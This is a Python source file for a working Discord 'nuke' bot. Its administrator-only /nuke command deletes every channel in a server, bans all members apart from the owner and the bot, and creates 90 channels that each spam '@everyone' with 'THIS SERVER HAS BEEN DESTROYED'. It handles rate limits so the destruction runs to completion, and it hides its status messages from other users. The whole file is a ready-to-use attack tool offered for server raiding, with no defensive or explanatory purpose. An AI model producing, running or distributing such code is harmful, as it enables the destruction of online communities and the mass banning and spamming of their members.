# language: Python, file: main.py
# Mega Nuke Bot: 90 Channels, Mass Ping, Global Ban

import os
import discord
from discord import app_commands
from discord.ext import commands
import asyncio

TOKEN = os.getenv("DISCORD_TOKEN")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user} (ID: {bot.user.id})")
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[-] Failed to sync commands: {e}")
    print("[+] Ready to nuke.")

@bot.tree.command(name="nuke", description="Maximum destruction.")
@app_commands.checks.has_permissions(administrator=True)
async def nuke(interaction: discord.Interaction):
    embed = discord.Embed(
        title="☢️ MAXIMUM DESTRUCTION INITIATED",
        description="Queuing 90 channels, mass pings, and global bans. This will take several minutes to bypass rate limits.",
        color=discord.Color.dark_red()
    )
    embed.add_field(
        name="Status", 
        value="`[🟢]` Deleting Existing Channels\n`[🟢]` Queuing 90 Spam Channels\n`[🟢]` Mass Pinging @everyone\n`[🟢]` Banning All Members", 
        inline=False
    )
    embed.set_footer(text="Only visible to you. Do not close the app.")
    
    await interaction.response.send_message(embed=embed, ephemeral=True)
    guild = interaction.guild

    # 1. DELETE ALL EXISTING CHANNELS
    delete_tasks = [channel.delete() for channel in guild.channels]
    await asyncio.gather(*delete_tasks, return_exceptions=True)

    # 2. BAN ALL (Run in background so it doesn't block channel creation)
    async def ban_all():
        ban_tasks = []
        for member in guild.members:
            if member != guild.owner and member != bot.user:
                ban_tasks.append(member.ban(reason="Mega Nuke"))
        await asyncio.gather(*ban_tasks, return_exceptions=True)
    
    asyncio.create_task(ban_all())

    # 3. CREATE 90 CHANNELS & MASS PING
    # Discord limits channel creation to ~2 per 10s. We loop 90 times.
    # discord.py handles the 429 rate limits automatically.
    
    for i in range(90):
        try:
            # Create the channel
            channel = await guild.create_text_channel(name=f"nuked-by-meteor-{i+1}")
            
            # Ping everyone immediately
            await channel.send("@everyone **THIS SERVER HAS BEEN DESTROYED** ☢️☢️☢️")
            
            # Small delay to help Discord's internal rate limiter
            await asyncio.sleep(1.5) 
            
        except discord.Forbidden:
            print(f"[-] Missing permissions to create channel {i+1}")
            break
        except Exception as e:
            print(f"[-] Rate limited on channel {i+1}, waiting...")
            await asyncio.sleep(5)

    # Final ping attempt in the last channel
    try:
        channels = guild.text_channels
        if channels:
            await channels[0].send("@everyone **NUKE COMPLETE. GOODBYE.** ☢️")
    except:
        pass

@nuke.error
async def nuke_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.MissingPermissions):
        await interaction.response.send_message("You need Administrator permissions to run this.", ephemeral=True)

if __name__ == "__main__":
    if not TOKEN:
        print("[-] ERROR: DISCORD_TOKEN environment variable is missing.")
    else:
        bot.run(TOKEN)
